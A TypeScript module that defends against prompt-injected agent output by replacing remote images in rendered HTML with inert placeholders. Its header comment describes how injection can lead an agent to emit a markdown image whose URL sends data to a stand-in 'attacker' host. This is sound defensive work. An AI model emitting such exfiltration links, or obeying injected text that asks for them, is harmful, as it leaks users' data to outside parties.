/**
 * T-674 — agent output is untrusted (prompt injection can make it say
 * `![x](https://attacker/p?d=<data>)`). DOMPurify keeps `<img src>`, so the
 * renderer would fetch that URL by itself and leak the query string. Run this
 * on already-sanitized HTML: every `<img>`/`<source>` whose source is not
 * local (`data:`, `blob:` or a relative/app path) is replaced by an inert text
 * placeholder that shows what was blocked.
 */
// Local = nothing leaves the machine: inline data, blob:, file:, a Windows drive path, or a
// relative/app path. Any other scheme (and protocol-relative `//host`) is a network URL.
const LOCAL_SRC_RE = /^(data:image\/|blob:|file:|[a-z]:[\\/]|(?![a-z][a-z0-9+.-]*:|\/\/)[^\s])/i;

function isLocalSource(src: string): boolean {
  return LOCAL_SRC_RE.test(src.trim());
}

export function blockRemoteImages(safeHtml: string): string {
  if (!/<(img|source)\b/i.test(safeHtml)) return safeHtml;
  const doc = new DOMParser().parseFromString(`<body>${safeHtml}</body>`, 'text/html');
  for (const el of Array.from(doc.body.querySelectorAll('img, source'))) {
    const src = el.getAttribute('src') ?? '';
    const srcset = el.getAttribute('srcset') ?? '';
    const remoteSrc = src !== '' && !isLocalSource(src);
    const remoteSet = srcset.split(',').some((part) => {
      const url = part.trim().split(/\s+/)[0] ?? '';
      return url !== '' && !isLocalSource(url);
    });
    if (!remoteSrc && !remoteSet) continue;
    if (el.tagName === 'SOURCE') {
      el.remove();
      continue;
    }
    const alt = el.getAttribute('alt')?.trim();
    const placeholder = doc.createElement('span');
    placeholder.className = 'md-image-blocked';
    placeholder.textContent = `[${alt || 'image'} — remote image blocked: ${src}]`;
    el.replaceWith(placeholder);
  }
  return doc.body.innerHTML;
}
